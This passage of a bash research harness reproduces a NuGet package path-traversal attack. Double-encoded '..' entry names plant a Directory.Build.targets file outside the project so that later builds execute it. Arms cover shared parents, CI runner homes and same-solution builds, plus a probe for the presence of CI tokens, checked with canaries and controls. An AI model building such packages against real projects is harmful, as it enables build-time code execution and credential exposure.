  [ "$rc" -eq 0 ] || { echo "RESTORE-FAIL arm=${LAST_ARM:-?} rc=$rc" >&2; tail -4 "$fix/last-restore.log" | sed 's/^/  | /' >&2; }
  echo "$rc"
}

canaries() { # $1 = fixture root -> comma list of canary basenames
  local fix="$1" n
  n=$(ls -1 "$fix/canary" 2>/dev/null | wc -l | tr -d ' ')
  if [ "$n" = "0" ]; then echo "none"; else ls -1 "$fix/canary" | tr '\n' ',' | sed 's/,$//'; fi
}

verdict() { # $1 arm  $2 expected  $3 observed
  if [ "$2" = "$3" ]; then echo "VERDICT arm=$1 expected=$2 observed=$3 PASS"; else echo "VERDICT arm=$1 expected=$2 observed=$3 FAIL"; fi
}

depth_entry() { # $1 = N -> the DOUBLE-encoded contentFiles entry name
  local n="$1" p="contentFiles/any/any/" i=1
  while [ "$i" -le "$n" ]; do p="${p}%252e%252e/"; i=$((i+1)); done
  echo "${p}Directory.Build.targets"
}

companion_entry() { # $1 = N -> the package-relative path the unescaped '..' resolves to
  case "$1" in
    1) echo "contentFiles/any/Directory.Build.targets" ;;
    2) echo "contentFiles/Directory.Build.targets" ;;
    3) echo "Directory.Build.targets" ;;
    *) echo "" ;;
  esac
}

mkpkg_n() { # $1 = out, $2 = payload, $3 = N, $4 = "companion"|"nocompanion"
  local out="$1" payload="$2" n="$3" mode="$4" comp
  if [ "$mode" = "companion" ]; then
    comp="$(companion_entry "$n")"
    if [ -n "$comp" ]; then
      python3 -I "$(dirname "$out")/../mkpkg.py" "$out" Lab.DataOnly 1.0.0 "$payload" \
        "$(depth_entry "$n")" "$comp" >/dev/null
    else
      python3 -I "$(dirname "$out")/../mkpkg.py" "$out" Lab.DataOnly 1.0.0 "$payload" \
        "$(depth_entry "$n")" >/dev/null
    fi
  else
    python3 -I "$(dirname "$out")/../mkpkg.py" "$out" Lab.DataOnly 1.0.0 "$payload" \
      "$(depth_entry "$n")" >/dev/null
  fi
}

root_props_items() { # $1 = project dir, $2 = projname -> count of emitted contentFiles items
  local f="$1/obj/$2.csproj.nuget.g.props"
  if [ -f "$f" ]; then grep -c "None Include" "$f" 2>/dev/null || echo 0; else echo 0; fi
}

props_mentions() { # $1 = project dir, $2 = projname, $3 = needle -> yes/no
  local f="$1/obj/$2.csproj.nuget.g.props"
  if [ -f "$f" ] && grep -qi "$3" "$f" 2>/dev/null; then echo yes; else echo no; fi
}

line_field() { # $1 = file, $2 = key -> value or "-"
  local v=""
  [ -f "$1" ] && v="$(sed -n "s/^$2=//p" "$1" | head -1)"
  [ -n "$v" ] || v="-"
  echo "$v"
}

sol_two() { # $1 = path, $2 = first project rel, $3 = second project rel, $4 = first GUID, $5 = second GUID
  # A .sln with an EXPLICIT sln-level build order (ProjectDependencies), no
  # ProjectReference edge anywhere: the solution graph, not the project graph,
  # decides which project is built (and therefore evaluated) first.
  cat > "$1" <<SLN
Microsoft Visual Studio Solution File, Format Version 12.00
# Visual Studio Version 17
Project("{9A19103F-16F7-4668-BE54-9A1E7A4F7556}") = "A", "$2", "{$4}"
EndProject
Project("{9A19103F-16F7-4668-BE54-9A1E7A4F7556}") = "B", "$3", "{$5}"
	ProjectSection(ProjectDependencies) = postProject
		{$4} = {$4}
	EndProjectSection
EndProject
Global
	GlobalSection(SolutionConfigurationPlatforms) = preSolution
		Debug|Any CPU = Debug|Any CPU
	EndGlobalSection
	GlobalSection(ProjectConfigurationPlatforms) = postSolution
		{$4}.Debug|Any CPU.ActiveCfg = Debug|Any CPU
		{$4}.Debug|Any CPU.Build.0 = Debug|Any CPU
		{$5}.Debug|Any CPU.ActiveCfg = Debug|Any CPU
		{$5}.Debug|Any CPU.Build.0 = Debug|Any CPU
	EndGlobalSection
EndGlobal
SLN
}

sol_two_rev() { # $1 = path, $2 = A rel, $3 = B rel, $4 = Aguid, $5 = Bguid ; B builds FIRST
  cat > "$1" <<SLN
Microsoft Visual Studio Solution File, Format Version 12.00
# Visual Studio Version 17
Project("{9A19103F-16F7-4668-BE54-9A1E7A4F7556}") = "A", "$2", "{$4}"
	ProjectSection(ProjectDependencies) = postProject
		{$5} = {$5}
	EndProjectSection
EndProject
Project("{9A19103F-16F7-4668-BE54-9A1E7A4F7556}") = "B", "$3", "{$5}"
EndProject
Global
	GlobalSection(SolutionConfigurationPlatforms) = preSolution
		Debug|Any CPU = Debug|Any CPU
	EndGlobalSection
	GlobalSection(ProjectConfigurationPlatforms) = postSolution
		{$4}.Debug|Any CPU.ActiveCfg = Debug|Any CPU
		{$4}.Debug|Any CPU.Build.0 = Debug|Any CPU
		{$5}.Debug|Any CPU.ActiveCfg = Debug|Any CPU
		{$5}.Debug|Any CPU.Build.0 = Debug|Any CPU
	EndGlobalSection
EndGlobal
SLN
}

# ---------------------------------------------------------------- strictly edge-free solutions
sol_two_nodep() { # $1 = path, $2 = first project rel, $3 = second project rel, $4 = G1, $5 = G2
  # NO ProjectReference and NO solution-level dependency: MSBuild has no edge of ANY kind.
  # The .sln simply lists A then B; with one node the projects are built/evaluated in order.
  cat > "$1" <<SLN
Microsoft Visual Studio Solution File, Format Version 12.00
# Visual Studio Version 17
Project("{9A19103F-16F7-4668-BE54-9A1E7A4F7556}") = "A", "$2", "{$4}"
EndProject
Project("{9A19103F-16F7-4668-BE54-9A1E7A4F7556}") = "B", "$3", "{$5}"
EndProject
Global
	GlobalSection(SolutionConfigurationPlatforms) = preSolution
		Debug|Any CPU = Debug|Any CPU
	EndGlobalSection
	GlobalSection(ProjectConfigurationPlatforms) = postSolution
		{$4}.Debug|Any CPU.ActiveCfg = Debug|Any CPU
		{$4}.Debug|Any CPU.Build.0 = Debug|Any CPU
		{$5}.Debug|Any CPU.ActiveCfg = Debug|Any CPU
		{$5}.Debug|Any CPU.Build.0 = Debug|Any CPU
	EndGlobalSection
EndGlobal
SLN
}

sol_two_nodep_rev() { # same, but the .sln lists B FIRST (control: observer evaluated first)
  cat > "$1" <<SLN
Microsoft Visual Studio Solution File, Format Version 12.00
# Visual Studio Version 17
Project("{9A19103F-16F7-4668-BE54-9A1E7A4F7556}") = "B", "$3", "{$5}"
EndProject
Project("{9A19103F-16F7-4668-BE54-9A1E7A4F7556}") = "A", "$2", "{$4}"
EndProject
Global
	GlobalSection(SolutionConfigurationPlatforms) = preSolution
		Debug|Any CPU = Debug|Any CPU
	EndGlobalSection
	GlobalSection(ProjectConfigurationPlatforms) = postSolution
		{$4}.Debug|Any CPU.ActiveCfg = Debug|Any CPU
		{$4}.Debug|Any CPU.Build.0 = Debug|Any CPU
		{$5}.Debug|Any CPU.ActiveCfg = Debug|Any CPU
		{$5}.Debug|Any CPU.Build.0 = Debug|Any CPU
	EndGlobalSection
EndGlobal
SLN
}

# Runnable root-level project (excludes src/ so the root glob does not swallow it).
root_project_with_pkg() { # $1 = path, $2 = tfm
  cat > "$1" <<EOF
<Project Sdk="Microsoft.NET.Sdk">
  <PropertyGroup><TargetFramework>$2</TargetFramework></PropertyGroup>
  <ItemGroup><Compile Remove="src/**/*.cs" /></ItemGroup>
  <ItemGroup>
    <PackageReference Include="Lab.DataOnly" Version="1.0.0" ExcludeAssets="build;buildTransitive;analyzers" />
  </ItemGroup>
</Project>
EOF
  echo 'namespace FixtureA; public class C {}' > "$(dirname "$1")/A.cs"
}

# ---------------------------------------------------------------- anchors
arm_B() { # the baseline decision replayed: plant, then the NEXT build executes it
  local fix sdk tfm rc1 rc2 c1 c2 planted items
  fix="$(new_fixture B)"; sdk="$1"; tfm="$(tfm_for "$sdk")"
  feed_config "$fix" "$fix/feed"; global_json "$fix" "$sdk"; set_env "$fix"
  write_payload "$fix/payload.targets" "B"; write_mkpkg "$fix/mkpkg.py"
  mkpkg_n "$fix/feed/Lab.DataOnly.1.0.0.nupkg" "$fix/payload.targets" 3 companion \
    || { echo "HARNESS-ERROR B mkpkg"; return; }
  project "$fix/repo/src/Victim" "$tfm" "pkg:Lab.DataOnly:build;buildTransitive;analyzers"
  rc1="$(bld "$fix" "$fix/repo/src/Victim")"
  planted=no; [ -f "$fix/repo/src/Victim/Directory.Build.targets" ] && planted=yes
  c1="$(canaries "$fix")"
  rc2="$(bld "$fix" "$fix/repo/src/Victim")"
  c2="$(canaries "$fix")"
  items="$(root_props_items "$fix/repo/src/Victim" Victim)"
  echo "RESULT arm=B sdk=$sdk rc1=$rc1 props_items=$items planted=$planted canary_after_build1=$([ "$c1" = none ] && echo no || echo yes) rc2=$rc2 canary_after_build2=$([ "$c2" = none ] && echo no || echo yes)"
  verdict B "canary_after_build2=yes" "canary_after_build2=$([ "$c2" = none ] && echo no || echo yes)"
}

arm_CTL() { # negative control: same bytes, plain entry name (lands inside bin/, inert)
  local fix sdk tfm rc1 rc2 planted c2
  fix="$(new_fixture CTL)"; sdk="$1"; tfm="$(tfm_for "$sdk")"
  feed_config "$fix" "$fix/feed"; global_json "$fix" "$sdk"; set_env "$fix"
  write_payload "$fix/payload.targets" "CTL"; write_mkpkg "$fix/mkpkg.py"
  python3 -I "$fix/mkpkg.py" "$fix/feed/Lab.DataOnly.1.0.0.nupkg" Lab.DataOnly 1.0.0 "$fix/payload.targets" \
    "contentFiles/any/any/Directory.Build.targets" >/dev/null || { echo "HARNESS-ERROR CTL mkpkg"; return; }
  project "$fix/repo/src/Victim" "$tfm" "pkg:Lab.DataOnly:build;buildTransitive;analyzers"
  rc1="$(bld "$fix" "$fix/repo/src/Victim")"
  planted=no; [ -f "$fix/repo/src/Victim/Directory.Build.targets" ] && planted=yes
  rc2="$(bld "$fix" "$fix/repo/src/Victim")"
  c2="$(canaries "$fix")"
  echo "RESULT arm=CTL sdk=$sdk rc1=$rc1 planted=$planted rc2=$rc2 canary_after_build2=$([ "$c2" = none ] && echo no || echo yes)"
  verdict CTL "planted=no,canary_after_build2=no" "planted=$planted,canary_after_build2=$([ "$c2" = none ] && echo no || echo yes)"
}

arm_CAP4() { # the cap: N=4 has no shippable companion -> Exists() false -> nothing copied
  local fix sdk tfm rc1 rc2 items planted c2
  fix="$(new_fixture CAP4)"; sdk="$1"; tfm="$(tfm_for "$sdk")"
  feed_config "$fix" "$fix/feed"; global_json "$fix" "$sdk"; set_env "$fix"
  write_payload "$fix/payload.targets" "CAP4"; write_mkpkg "$fix/mkpkg.py"
  mkpkg_n "$fix/feed/Lab.DataOnly.1.0.0.nupkg" "$fix/payload.targets" 4 nocompanion \
    || { echo "HARNESS-ERROR CAP4 mkpkg"; return; }
  project "$fix/repo/src/Victim" "$tfm" "pkg:Lab.DataOnly:build;buildTransitive;analyzers"
  rc1="$(bld "$fix" "$fix/repo/src/Victim")"
  rc2="$(bld "$fix" "$fix/repo/src/Victim")"
  items="$(root_props_items "$fix/repo/src/Victim" Victim)"
  planted=no
  [ -f "$fix/repo/src/Directory.Build.targets" ] && planted=yes
  [ -f "$fix/repo/Directory.Build.targets" ] && planted=yes
  [ -f "$fix/Directory.Build.targets" ] && planted=yes
  c2="$(canaries "$fix")"
  echo "RESULT arm=CAP4 sdk=$sdk rc1=$rc1 props_items=$items planted=$planted rc2=$rc2 canaries=$c2"
  verdict CAP4 "planted=no,canaries=none" "planted=$planted,canaries=$c2"
}

arm_SHALLOW() { # R1 R6 shape: project at checkout root, -o artifacts/bin (depth 2)
  local fix sdk tfm rc1 rc2 p_ws p_sib c2
  fix="$(new_fixture SHALLOW)"; sdk="$1"; tfm="$(tfm_for "$sdk")"
  global_json "$fix" "$sdk"; global_json "$fix/ws/repo" "$sdk"; global_json "$fix/ws/sibling" "$sdk"
  feed_config "$fix/ws/repo" "$fix/feed"; feed_config "$fix/ws/sibling" "$fix/feed"
  set_env "$fix"
  write_payload "$fix/payload.targets" "SHALLOW"; write_mkpkg "$fix/mkpkg.py"
  mkpkg_n "$fix/feed/Lab.DataOnly.1.0.0.nupkg" "$fix/payload.targets" 3 companion \
    || { echo "HARNESS-ERROR SHALLOW mkpkg"; return; }
  project "$fix/ws/repo" "$tfm" "pkg:Lab.DataOnly:build;buildTransitive;analyzers"
  project "$fix/ws/sibling/App" "$tfm" ""
  rc1="$(bld "$fix/ws/repo" "$fix/ws/repo/repo.csproj" "-o artifacts/bin")"
  p_ws=no; [ -f "$fix/ws/Directory.Build.targets" ] && p_ws=yes
  rc2="$(bld "$fix/ws/sibling" "$fix/ws/sibling/App/App.csproj")"
  p_sib=no; [ -f "$fix/ws/sibling/Directory.Build.targets" ] && p_sib=yes
  c2="$(canaries "$fix")"
  echo "RESULT arm=SHALLOW sdk=$sdk rc1=$rc1 outdir=repo/artifacts/bin plant_shared_parent=$p_ws plant_in_sibling=$p_sib rc2=$rc2 canaries=$c2"
  verdict SHALLOW "plant_shared_parent=yes,canary=yes" "plant_shared_parent=$p_ws,canary=$([ "$c2" = none ] && echo no || echo yes)"
}

arm_CI() { # credential presence probe (R1 R9 replayed on this round's bits)
  local fix sdk tfm rc1 rc2 planted c2 probe items tok oidc oidctok nuget ciact
  fix="$(new_fixture CI)"; sdk="$1"; tfm="$(tfm_for "$sdk")"
  feed_config "$fix" "$fix/feed"; global_json "$fix" "$sdk"; set_env "$fix"
  write_payload_ci "$fix/payload.targets"; write_mkpkg "$fix/mkpkg.py"
  mkpkg_n "$fix/feed/Lab.DataOnly.1.0.0.nupkg" "$fix/payload.targets" 3 companion \
    || { echo "HARNESS-ERROR CI mkpkg"; return; }
  project "$fix/repo/src/Victim" "$tfm" "pkg:Lab.DataOnly:build;buildTransitive;analyzers"
  rc1="$(bld "$fix" "$fix/repo/src/Victim")"
  planted=no; [ -f "$fix/repo/src/Victim/Directory.Build.targets" ] && planted=yes
  rc2="$(bld "$fix" "$fix/repo/src/Victim")"
  c2="$(canaries "$fix")"
  items="$(root_props_items "$fix/repo/src/Victim" Victim)"
  probe="$fix/canary/ci-probe-Victim.txt"
  tok=not-sampled; oidc=not-sampled; oidctok=not-sampled; nuget=not-sampled; ciact=not-sampled
  if [ -f "$probe" ]; then
    tok="$(line_field "$probe" token_present)"
    oidc="$(line_field "$probe" oidc_url_present)"
    oidctok="$(line_field "$probe" oidc_request_token_present)"
    nuget="$(line_field "$probe" nuget_auth_present)"
    ciact="$(line_field "$probe" ci_env)"
  fi
  echo "RESULT arm=CI sdk=$sdk rc1=$rc1 props_items=$items planted=$planted rc2=$rc2 canary_after_build2=$([ "$c2" = none ] && echo no || echo yes) ci_env=$ciact token_present=$tok oidc_url_present=$oidc oidc_request_token_present=$oidctok nuget_auth_present=$nuget"
  verdict CI "canary_after_build2=yes" "canary_after_build2=$([ "$c2" = none ] && echo no || echo yes)"
}

# ---------------------------------------------------------------- R7 same invocation
arm_SAMEBUILD() { # ONE build invocation, NO ProjectReference edge, sln-level order + single node
  local fix sdk tfm rc c p_root order si
  fix="$(new_fixture SAMEBUILD)"; sdk="$1"; tfm="$(tfm_for "$sdk")"
  feed_config "$fix" "$fix/feed"; global_json "$fix" "$sdk"; global_json "$fix/repo" "$sdk"; set_env "$fix"
  write_payload "$fix/payload.targets" "SAMEBUILD"; write_mkpkg "$fix/mkpkg.py"
  mkpkg_n "$fix/feed/Lab.DataOnly.1.0.0.nupkg" "$fix/payload.targets" 3 companion \
    || { echo "HARNESS-ERROR SAMEBUILD mkpkg"; return; }
  mkdir -p "$fix/repo"
  root_project_with_pkg "$fix/repo/A.csproj" "$tfm"
  project "$fix/repo/src/B" "$tfm" ""
  sol_two "$fix/repo/sol.sln" "A.csproj" "src\\B\\B.csproj" \
    "11111111-1111-1111-1111-111111111111" "22222222-2222-2222-2222-222222222222"
  restore "$fix/repo" "$fix/repo/sol.sln" >/dev/null
  order="A,B"
  rc="$(bld "$fix/repo" "$fix/repo/sol.sln" "--no-restore -m:1 -p:BuildInParallel=false")"
  c="$(canaries "$fix")"
  p_root=no; [ -f "$fix/repo/Directory.Build.targets" ] && p_root=yes
  si=no; [ "$c" != "none" ] && si=yes
  echo "RESULT arm=SAMEBUILD sdk=$sdk rc=$rc builds=1 sln_order=$order msbuild=node1 pkg_project=A observer=B observer_refs_A=no plant_at_checkout_root=$p_root same_invocation=$si canaries=$c"
  [ -f "$fix/canary/canary-SAMEBUILD-B.txt" ] && echo "PROBE arm=SAMEBUILD canary=$(tr '\n' '|' < "$fix/canary/canary-SAMEBUILD-B.txt")"
  verdict SAMEBUILD "same_invocation=yes" "same_invocation=$si"
}

arm_SAMEBUILD_REV() { # control: the same solution, build order reversed -> observer builds first
  local fix sdk tfm rc c p_root
  fix="$(new_fixture SAMEBUILD-REV)"; sdk="$1"; tfm="$(tfm_for "$sdk")"
  feed_config "$fix" "$fix/feed"; global_json "$fix" "$sdk"; global_json "$fix/repo" "$sdk"; set_env "$fix"
  write_payload "$fix/payload.targets" "SAMEBUILDREV"; write_mkpkg "$fix/mkpkg.py"
  mkpkg_n "$fix/feed/Lab.DataOnly.1.0.0.nupkg" "$fix/payload.targets" 3 companion \
    || { echo "HARNESS-ERROR SAMEBUILD-REV mkpkg"; return; }
  mkdir -p "$fix/repo"
  root_project_with_pkg "$fix/repo/A.csproj" "$tfm"
  project "$fix/repo/src/B" "$tfm" ""
  sol_two_rev "$fix/repo/sol.sln" "A.csproj" "src\\B\\B.csproj" \
    "11111111-1111-1111-1111-111111111111" "22222222-2222-2222-2222-222222222222"
  restore "$fix/repo" "$fix/repo/sol.sln" >/dev/null
  rc="$(bld "$fix/repo" "$fix/repo/sol.sln" "--no-restore -m:1 -p:BuildInParallel=false")"
  c="$(canaries "$fix")"
  p_root=no; [ -f "$fix/repo/Directory.Build.targets" ] && p_root=yes
  si=no; [ "$c" != "none" ] && si=yes
  echo "RESULT arm=SAMEBUILD-REV sdk=$sdk rc=$rc builds=1 sln_order=B,A msbuild=node1 pkg_project=A observer=B observer_refs_A=no plant_at_checkout_root=$p_root same_invocation=$si canaries=$c"
  verdict SAMEBUILD-REV "same_invocation=no" "same_invocation=$si"
}

arm_SAMEBUILD_PAR() { # diagnostic: same solution order, DEFAULT parallelism (no -m:1)
  local fix sdk tfm rc c p_root
  fix="$(new_fixture SAMEBUILD-PAR)"; sdk="$1"; tfm="$(tfm_for "$sdk")"
  feed_config "$fix" "$fix/feed"; global_json "$fix" "$sdk"; global_json "$fix/repo" "$sdk"; set_env "$fix"
  write_payload "$fix/payload.targets" "SAMEBUILDPAR"; write_mkpkg "$fix/mkpkg.py"
  mkpkg_n "$fix/feed/Lab.DataOnly.1.0.0.nupkg" "$fix/payload.targets" 3 companion \
    || { echo "HARNESS-ERROR SAMEBUILD-PAR mkpkg"; return; }
  mkdir -p "$fix/repo"
  root_project_with_pkg "$fix/repo/A.csproj" "$tfm"
  project "$fix/repo/src/B" "$tfm" ""
  sol_two "$fix/repo/sol.sln" "A.csproj" "src\\B\\B.csproj" \
    "11111111-1111-1111-1111-111111111111" "22222222-2222-2222-2222-222222222222"
  restore "$fix/repo" "$fix/repo/sol.sln" >/dev/null
  rc="$(bld "$fix/repo" "$fix/repo/sol.sln" "--no-restore")"
  c="$(canaries "$fix")"
  p_root=no; [ -f "$fix/repo/Directory.Build.targets" ] && p_root=yes
  echo "RESULT arm=SAMEBUILD-PAR sdk=$sdk rc=$rc builds=1 sln_order=A,B msbuild=default_parallel pkg_project=A observer=B plant_at_checkout_root=$p_root canaries=$c"
  echo "NOTE arm=SAMEBUILD-PAR diagnostic only: the R1 failure mode is reproduced/not reproduced; the claim rests on SAMEBUILD vs SAMEBUILD-REV"
}

# ---------------------------------------------------------------- R6 / P5
arm_OUT1() { # -o out (depth 1): landing is 2 levels above the checkout
  local fix sdk tfm rc1 rc2 p_home p_work p_repo patch
  fix="$(new_fixture OUT1)"; sdk="$1"; tfm="$(tfm_for "$sdk")"
  # a real-looking agent layout: <home>/work/<repo> is the checkout, <home> is the agent home
  global_json "$fix" "$sdk"; global_json "$fix/home/runner/work/repo" "$sdk"
  global_json "$fix/home/runner/work/otherrepo" "$sdk"
  feed_config "$fix/home/runner/work/repo" "$fix/feed"
  feed_config "$fix/home/runner/work/otherrepo" "$fix/feed"
  set_env "$fix"
  write_payload "$fix/payload.targets" "OUT1"; write_mkpkg "$fix/mkpkg.py"
  mkpkg_n "$fix/feed/Lab.DataOnly.1.0.0.nupkg" "$fix/payload.targets" 3 companion \
    || { echo "HARNESS-ERROR OUT1 mkpkg"; return; }
  project "$fix/home/runner/work/repo" "$tfm" "pkg:Lab.DataOnly:build;buildTransitive;analyzers"
  project "$fix/home/runner/work/otherrepo/App" "$tfm" ""
  rc1="$(bld "$fix/home/runner/work/repo" "$fix/home/runner/work/repo/repo.csproj" "-o out")"
  p_home=no; [ -f "$fix/home/runner/Directory.Build.targets" ] && p_home=yes
  p_work=no; [ -f "$fix/home/runner/work/Directory.Build.targets" ] && p_work=yes
  p_repo=no; [ -f "$fix/home/runner/work/repo/Directory.Build.targets" ] && p_repo=yes
  patch="$fix/home/runner"
  rc2="$(bld "$fix/home/runner/work/otherrepo" "$fix/home/runner/work/otherrepo/App/App.csproj")"
  c2="$(canaries "$fix")"
  echo "RESULT arm=OUT1 sdk=$sdk rc1=$rc1 outdir_depth=1 plant_home=$p_home plant_work=$p_work plant_repo_root=$p_repo expected_landing=$patch rc2=$rc2 canaries=$c2"
  verdict OUT1 "plant_home=yes,canary=yes" "plant_home=$p_home,canary=$([ "$c2" = none ] && echo no || echo yes)"
}

arm_NOREPO() { # NO CLI output flag: the repo commits AppendTargetFrameworkToOutputPath=false
  local fix sdk tfm rc1 rc2 p_ws p_sib c2
  fix="$(new_fixture NOREPO)"; sdk="$1"; tfm="$(tfm_for "$sdk")"
  global_json "$fix" "$sdk"; global_json "$fix/ws/repo" "$sdk"; global_json "$fix/ws/sibling" "$sdk"
  feed_config "$fix/ws/repo" "$fix/feed"; feed_config "$fix/ws/sibling" "$fix/feed"
  set_env "$fix"
  write_payload "$fix/payload.targets" "NOREPO"; write_mkpkg "$fix/mkpkg.py"
  mkpkg_n "$fix/feed/Lab.DataOnly.1.0.0.nupkg" "$fix/payload.targets" 3 companion \
    || { echo "HARNESS-ERROR NOREPO mkpkg"; return; }
  cat > "$fix/ws/repo/Directory.Build.props" <<'EOF'
<Project>
  <!-- committed repo property, no CI flag: output trees are bin/<cfg>/ (no TFM segment) -->
  <PropertyGroup>
    <AppendTargetFrameworkToOutputPath>false</AppendTargetFrameworkToOutputPath>
  </PropertyGroup>
</Project>
EOF
  project "$fix/ws/repo" "$tfm" "pkg:Lab.DataOnly:build;buildTransitive;analyzers"
  project "$fix/ws/sibling/App" "$tfm" ""
  rc1="$(bld "$fix/ws/repo" "$fix/ws/repo/repo.csproj")"
  p_ws=no; [ -f "$fix/ws/Directory.Build.targets" ] && p_ws=yes
  p_repo=no; [ -f "$fix/ws/repo/Directory.Build.targets" ] && p_repo=yes
  rc2="$(bld "$fix/ws/sibling" "$fix/ws/sibling/App/App.csproj")"
  p_sib=no; [ -f "$fix/ws/sibling/Directory.Build.targets" ] && p_sib=yes
  c2="$(canaries "$fix")"
  echo "RESULT arm=NOREPO sdk=$sdk rc1=$rc1 cli_output_flag=no committed_prop=AppendTargetFrameworkToOutputPath=false plant_shared_parent=$p_ws plant_repo_root=$p_repo plant_in_sibling=$p_sib rc2=$rc2 canaries=$c2"
  verdict NOREPO "plant_shared_parent=yes,canary=yes" "plant_shared_parent=$p_ws,canary=$([ "$c2" = none ] && echo no || echo yes)"
}

arm_PUBLISH() { # dotnet publish -o <dir OUTSIDE the checkout> -> landing under the runner home
  local fix sdk tfm rc rc_pub p_home p_work p_repo p_pubdir c2 pub
  fix="$(new_fixture PUBLISH)"; sdk="$1"; tfm="$(tfm_for "$sdk")"
  global_json "$fix" "$sdk"; global_json "$fix/home/runner/work/repo" "$sdk"
  global_json "$fix/home/runner/work/otherrepo" "$sdk"
  feed_config "$fix/home/runner/work/repo" "$fix/feed"
  feed_config "$fix/home/runner/work/otherrepo" "$fix/feed"
  set_env "$fix"
  write_payload "$fix/payload.targets" "PUBLISH"; write_mkpkg "$fix/mkpkg.py"
  mkpkg_n "$fix/feed/Lab.DataOnly.1.0.0.nupkg" "$fix/payload.targets" 3 companion \
    || { echo "HARNESS-ERROR PUBLISH mkpkg"; return; }
  project "$fix/home/runner/work/repo" "$tfm" "pkg:Lab.DataOnly:build;buildTransitive;analyzers"
  project "$fix/home/runner/work/otherrepo/App" "$tfm" ""
  pub="$fix/home/runner/work/_temp/publish"
  rc_pub=0
  ( cd "$fix/home/runner/work/repo" && dotnet publish "$fix/home/runner/work/repo/repo.csproj" -nodeReuse:false -v:m --nologo -o "$pub" ) > "$fix/last-publish.log" 2>&1
  rc_pub=$?
  rc=0
  p_home=no; [ -f "$fix/home/runner/Directory.Build.targets" ] && p_home=yes
  p_work=no; [ -f "$fix/home/runner/work/Directory.Build.targets" ] && p_work=yes
  p_repo=no; [ -f "$fix/home/runner/work/repo/Directory.Build.targets" ] && p_repo=yes
  p_pubdir=no; [ -d "$pub" ] && p_pubdir=yes
  rc2="$(bld "$fix/home/runner/work/otherrepo" "$fix/home/runner/work/otherrepo/App/App.csproj")"
  c2="$(canaries "$fix")"
  echo "RESULT arm=PUBLISH sdk=$sdk rc_publish=$rc_pub publish_dir=work/_temp/publish outside_checkout=yes plant_runner_home=$p_home plant_work=$p_work plant_repo_root=$p_repo build_outdir_default=yes rc2=$rc2 canaries=$c2"
  verdict PUBLISH "canary=yes" "canary=$([ "$c2" = none ] && echo no || echo yes)"
}

arm_DEFREACH() { # default layout, project at checkout root: the landing is exactly the checkout root
  local fix sdk tfm rc1 p_root p_ws
  fix="$(new_fixture DEFREACH)"; sdk="$1"; tfm="$(tfm_for "$sdk")"
  global_json "$fix" "$sdk"; global_json "$fix/ws/repo" "$sdk"
  feed_config "$fix/ws/repo" "$fix/feed"; set_env "$fix"
  write_payload "$fix/payload.targets" "DEFREACH"; write_mkpkg "$fix/mkpkg.py"
  mkpkg_n "$fix/feed/Lab.DataOnly.1.0.0.nupkg" "$fix/payload.targets" 3 companion \
    || { echo "HARNESS-ERROR DEFREACH mkpkg"; return; }
  project "$fix/ws/repo" "$tfm" "pkg:Lab.DataOnly:build;buildTransitive;analyzers"
  rc1="$(bld "$fix/ws/repo" "$fix/ws/repo/repo.csproj")"
  p_root=no; [ -f "$fix/ws/repo/Directory.Build.targets" ] && p_root=yes
  p_ws=no;  [ -f "$fix/ws/Directory.Build.targets" ] && p_ws=yes
  echo "RESULT arm=DEFREACH sdk=$sdk rc1=$rc1 outdir=repo/bin/Debug/$tfm outdir_depth=3 plant_repo_root=$p_root plant_above_checkout=$p_ws"
  verdict DEFREACH "plant_repo_root=yes,plant_above_checkout=no" "plant_repo_root=$p_root,plant_above_checkout=$p_ws"
}

arm_SHADOW() { # P7: the victim repo ships its own Directory.Build.targets -> nearest ancestor wins
  local fix sdk tfm rc1 rc2 p_ws own c2
  fix="$(new_fixture SHADOW)"; sdk="$1"; tfm="$(tfm_for "$sdk")"
  global_json "$fix" "$sdk"; global_json "$fix/ws/repo" "$sdk"
  feed_config "$fix/ws/repo" "$fix/feed"; set_env "$fix"
  write_payload "$fix/payload.targets" "SHADOW"; write_mkpkg "$fix/mkpkg.py"
  mkpkg_n "$fix/feed/Lab.DataOnly.1.0.0.nupkg" "$fix/payload.targets" 3 companion \
    || { echo "HARNESS-ERROR SHADOW mkpkg"; return; }
  # the victim's own committed file at its checkout root (benign marker only)
  cat > "$fix/ws/repo/Directory.Build.targets" <<'EOF'
<Project>
  <Target Name="Dh12OwnTargets" BeforeTargets="Build;CoreCompile"
          Condition="'$(DH12_CANARY_DIR)' != ''">
    <WriteLinesToFile File="$(DH12_CANARY_DIR)/own-imported.txt" Lines="own-imported=yes" Overwrite="true" />
  </Target>
</Project>
EOF
  project "$fix/ws/repo" "$tfm" "pkg:Lab.DataOnly:build;buildTransitive;analyzers"
  rc1="$(bld "$fix/ws/repo" "$fix/ws/repo/repo.csproj" "-o artifacts/bin")"
  p_ws=no; [ -f "$fix/ws/Directory.Build.targets" ] && p_ws=yes
  own=no; [ -f "$fix/canary/own-imported.txt" ] && own=yes
  rc2="$(bld "$fix/ws/repo" "$fix/ws/repo/repo.csproj" "-o artifacts/bin")"
  c2="$(canaries "$fix")"
  echo "RESULT arm=SHADOW sdk=$sdk rc1=$rc1 outdir=artifacts/bin plant_shared_parent=$p_ws victim_own_targets=yes own_imported=$own rc2=$rc2 canaries=$c2"
  verdict SHADOW "plant_shared_parent=yes,canaries=own-imported.txt" "plant_shared_parent=$p_ws,canaries=$c2"
}

# ---------------------------------------------------------------- P1 carriers
arm_PROJREF() { # only A references the package; B references A and never the package
  local fix sdk tfm rc1 rc2 p_b p_a c1 c2
  fix="$(new_fixture PROJREF)"; sdk="$1"; tfm="$(tfm_for "$sdk")"
  feed_config "$fix" "$fix/feed"; global_json "$fix" "$sdk"; global_json "$fix/repo" "$sdk"; set_env "$fix"
  write_payload "$fix/payload.targets" "PROJREF"; write_mkpkg "$fix/mkpkg.py"
  mkpkg_n "$fix/feed/Lab.DataOnly.1.0.0.nupkg" "$fix/payload.targets" 3 companion \
    || { echo "HARNESS-ERROR PROJREF mkpkg"; return; }
  mkdir -p "$fix/repo"
  root_project_with_pkg "$fix/repo/A.csproj" "$tfm"
  project "$fix/repo/src/B" "$tfm" "ref:../../A.csproj"
  restore "$fix/repo" "$fix/repo/src/B/B.csproj" >/dev/null
  rc1="$(bld "$fix/repo" "$fix/repo/src/B/B.csproj" "--no-restore")"
  p_a=no; [ -f "$fix/repo/Directory.Build.targets" ] && p_a=yes
  p_b=no; [ -f "$fix/repo/src/B/Directory.Build.targets" ] && p_b=yes
  c1="$(canaries "$fix")"
  rc2="$(bld "$fix/repo" "$fix/repo/src/B/B.csproj" "--no-restore")"
  c2="$(canaries "$fix")"
  local btrav="no"
